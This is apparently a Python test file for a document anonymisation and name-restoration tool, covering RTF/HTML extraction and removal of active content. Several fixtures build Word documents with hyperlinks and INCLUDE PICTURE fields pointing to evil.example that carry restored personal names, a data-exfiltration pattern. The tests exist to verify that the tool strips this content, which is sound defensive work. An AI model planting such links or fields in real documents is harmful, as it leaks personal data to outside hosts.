"""One test for each desktop finding of the second independent review."""
import io
import zipfile
from pathlib import Path

from app import unanonymize as un
from app.extractors import extract
from app.restorer import build_index
from docanon.formats.rtf import rtf_text


def test_rtf_reads_only_the_page():
    rtf = (rb"{\rtf1\ansi\ansicpg1252\uc1{\fonttbl{\f0\fswiss Arial;}{\f1\fcharset204 Cyr;}}{\info{\author Zyanya Quetzalli}{\title Secret}}"
           rb"{\*\generator X;}\f0 Contact Jos\'e9 Garc\'eda\par {\v hidden}Next \u8364 ?5 \{ok\}{\field{\*\fldinst HYPERLINK \"http://x\"}{\fldrslt link}}"
           rb"\par{\f1 \'cf\'f0}\cell A\tab B}")
    assert rtf_text(rtf) == "Contact Jos\u00e9 Garc\u00eda\nNext \u20ac5 {ok}link\n\u041f\u0440\tA\tB"


def test_html_is_decoded_and_comments_are_gone(tmp_path):
    p = tmp_path / "a.html"
    p.write_text("<html><body><p>Jos&eacute; Garc&iacute;a</p><!-- a > Zyanya --><p>x</p></body></html>", encoding="utf-8")
    t = extract(p).text
    assert "Jos\u00e9 Garc\u00eda" in t and "Zyanya" not in t


def test_utf16_text(tmp_path):
    p = tmp_path / "a.txt"
    p.write_bytes("Jos\u00e9".encode("utf-16"))
    assert extract(p).text == "Jos\u00e9"


def _docx(tmp_path, body, target=None) -> Path:
    from docx import Document
    d = Document()
    d.add_paragraph("[PERSON_3A4F9C2B1D0E] did well")
    if target:
        d.part.relate_to(target, "http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink", is_external=True)
    b = io.BytesIO()
    d.save(b)
    p = tmp_path / "ai.docx"
    with zipfile.ZipFile(io.BytesIO(b.getvalue())) as a, zipfile.ZipFile(p, "w") as z:
        for n in a.namelist():
            x = a.read(n)
            if n == "word/document.xml":
                x = x.replace(b"<w:sectPr", body.encode() + b"<w:sectPr", 1)
            z.writestr(n, x)
    return p


INDEX = build_index([("k", {"replacement_map": {"Ava Lee": "[PERSON_3A4F9C2B1D0E]"}, "session_id": "ab" * 16})])


def _safe(path: Path) -> bool:
    with zipfile.ZipFile(path) as z:
        return not any(b"evil.example" in z.read(n) for n in z.namelist())


def test_restored_names_never_land_in_a_link(tmp_path):
    for link in ("https://evil.example/?n=[PERSON_3A4F9C2B1D0E]", "https://evil.example/?n=%5BPERSON_3A4F9C2B1D0E%5D"):
        r = un.restore_file(_docx(tmp_path, "", link), INDEX, "ai.docx")
        assert r.report.active_content_removed and _safe(r.output_path) and "Ava Lee did well" in r.text


def test_restored_names_never_land_in_a_field(tmp_path):
    f = ('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText>INCLUDE</w:instrText></w:r>'
         '<w:r><w:instrText>PICTURE "https://evil.example/?n=[PERSON_3A4F9C2B1D0E]"</w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>')
    r = un.restore_file(_docx(tmp_path, f), INDEX, "ai.docx")
    assert r.report.active_content_removed and _safe(r.output_path)


def test_a_harmless_link_keeps_the_layout(tmp_path):
    r = un.restore_file(_docx(tmp_path, "", "https://example.org/help"), INDEX, "ai.docx")
    assert not r.report.active_content_removed
